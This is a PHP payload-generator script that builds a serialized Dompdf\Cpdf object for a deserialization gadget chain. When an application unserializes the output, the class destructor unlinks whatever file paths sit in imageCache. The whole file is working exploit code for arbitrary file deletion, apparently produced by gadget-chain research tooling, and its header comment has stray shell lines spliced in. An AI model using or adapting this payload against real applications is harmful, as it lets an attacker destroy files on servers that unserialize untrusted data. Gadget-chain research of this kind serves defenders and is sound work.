<?php
/**
 * PHP deserialization-chain payload generator
 * project: dompdf  chain: fd-exh-fd-1
 * chain: exh-fd-1: Dompdf\Cpdf::__destruct -> unlink(imageCache items) Strict: only unserialize() runs; destructor machinery does the rest. set -eu cd "$(dirname "$0")/../.." PHP=/data/phpggc-hunt/bin/php
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fd-exh-fd-1.php > payload.ser
 */

namespace Dompdf {
#[\AllowDynamicProperties]
class Cpdf {
    public $numObj;
    public $objects;
    public $catalogId;
    public $indirectReferenceId;
    public $embeddedFilesId;
    public $acroFormId;
    public $signatureMaxLen;
    public $pdfa;
    public $fonts;
    public $defaultFont;
    public $currentFont;
    public $currentBaseFont;
    public $currentFontNum;
    public $currentNode;
    public $currentPage;
    public $currentContents;
    public $numFonts;
    public $numStates;
    public $gstates;
    public $currentColor;
    public $currentStrokeColor;
    public $fillRule;
    public $currentLineStyle;
    public $currentLineTransparency;
    public $currentFillTransparency;
    public $stateStack;
    public $nStateStack;
    public $numPages;
    public $stack;
    public $nStack;
    public $looseObjects;
    public $addLooseObjects;
    public $infoObject;
    public $numImages;
    public $options;
    public $firstPageId;
    public $procsetObjectId;
    public $fontFamilies;
    public $fontcache;
    public $fontcacheVersion;
    public $tmp;
    public $currentTextState;
    public $messages;
    public $arc4;
    public $arc4_objnum;
    public $fileIdentifier;
    public $encrypted;
    public $encryptionKey;
    public $additionalXmpRdf;
    public $callback;
    public $nCallback;
    public $destinations;
    public $checkpoint;
    public $imagelist;
    public $imageAlphaList;
    public $imageCache;
    public $isUnicode;
    public $javascript;
    public $compressionReady;
    public $currentPageSize;
    public $stringSubsets;
    public $byteRange;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Dompdf\\Cpdf'))->newInstanceWithoutConstructor();
$v1->__props = ["numObj", "objects", "catalogId", "\x00*\x00indirectReferenceId", "\x00*\x00embeddedFilesId", "acroFormId", "signatureMaxLen", "pdfa", "fonts", "defaultFont", "currentFont", "currentBaseFont", "currentFontNum", "currentNode", "currentPage", "currentContents", "numFonts", "\x00Dompdf\\Cpdf\x00numStates", "\x00Dompdf\\Cpdf\x00gstates", "currentColor", "currentStrokeColor", "fillRule", "currentLineStyle", "currentLineTransparency", "currentFillTransparency", "stateStack", "nStateStack", "numPages", "stack", "nStack", "looseObjects", "addLooseObjects", "infoObject", "numImages", "options", "firstPageId", "procsetObjectId", "fontFamilies", "fontcache", "fontcacheVersion", "tmp", "currentTextState", "messages", "arc4", "arc4_objnum", "fileIdentifier", "encrypted", "encryptionKey", "additionalXmpRdf", "callback", "nCallback", "destinations", "checkpoint", "imagelist", "\x00*\x00imageAlphaList", "\x00*\x00imageCache", "isUnicode", "javascript", "\x00*\x00compressionReady", "\x00*\x00currentPageSize", "\x00*\x00stringSubsets", "\x00*\x00byteRange"];
setp($v1, "numObj", 0);
setp($v1, "objects", []);
setp($v1, "catalogId", null);
setp($v1, "indirectReferenceId", 0);
setp($v1, "embeddedFilesId", 0);
setp($v1, "acroFormId", null);
setp($v1, "signatureMaxLen", 5000);
setp($v1, "pdfa", false);
setp($v1, "fonts", []);
setp($v1, "defaultFont", "/data/phpggc-hunt/projects/dompdf/vendor/dompdf/dompdf/lib/fonts/Helvetica.afm");
setp($v1, "currentFont", "");
setp($v1, "currentBaseFont", "");
setp($v1, "currentFontNum", 0);
setp($v1, "currentNode", null);
setp($v1, "currentPage", null);
setp($v1, "currentContents", null);
setp($v1, "numFonts", 0);
setp($v1, "numStates", 0);
setp($v1, "gstates", []);
setp($v1, "currentColor", null);
setp($v1, "currentStrokeColor", null);
setp($v1, "fillRule", "nonzero");
setp($v1, "currentLineStyle", "");
setp($v1, "currentLineTransparency", ["mode" => "Normal", "opacity" => 1.0]);
setp($v1, "currentFillTransparency", ["mode" => "Normal", "opacity" => 1.0]);
setp($v1, "stateStack", []);
setp($v1, "nStateStack", 0);
setp($v1, "numPages", 0);
setp($v1, "stack", []);
setp($v1, "nStack", 0);
setp($v1, "looseObjects", []);
setp($v1, "addLooseObjects", []);
setp($v1, "infoObject", 0);
setp($v1, "numImages", 0);
setp($v1, "options", ["compression" => true]);
setp($v1, "firstPageId", null);
setp($v1, "procsetObjectId", null);
setp($v1, "fontFamilies", []);
setp($v1, "fontcache", "");
setp($v1, "fontcacheVersion", 6);
setp($v1, "tmp", "");
setp($v1, "currentTextState", "");
setp($v1, "messages", "");
setp($v1, "arc4", "");
setp($v1, "arc4_objnum", 0);
setp($v1, "fileIdentifier", "");
setp($v1, "encrypted", false);
setp($v1, "encryptionKey", "");
setp($v1, "additionalXmpRdf", "");
setp($v1, "callback", []);
setp($v1, "nCallback", 0);
setp($v1, "destinations", []);
setp($v1, "checkpoint", "");
setp($v1, "imagelist", []);
setp($v1, "imageAlphaList", []);
setp($v1, "imageCache", [0 => "/data/phpggc-hunt/projects/dompdf/exh/proof/fd-target-exh-fd-1.txt"]);
setp($v1, "isUnicode", false);
setp($v1, "javascript", "");
setp($v1, "compressionReady", false);
setp($v1, "currentPageSize", ["width" => 0, "height" => 0]);
setp($v1, "stringSubsets", []);
setp($v1, "byteRange", []);

echo hunt_ws($v1);
}
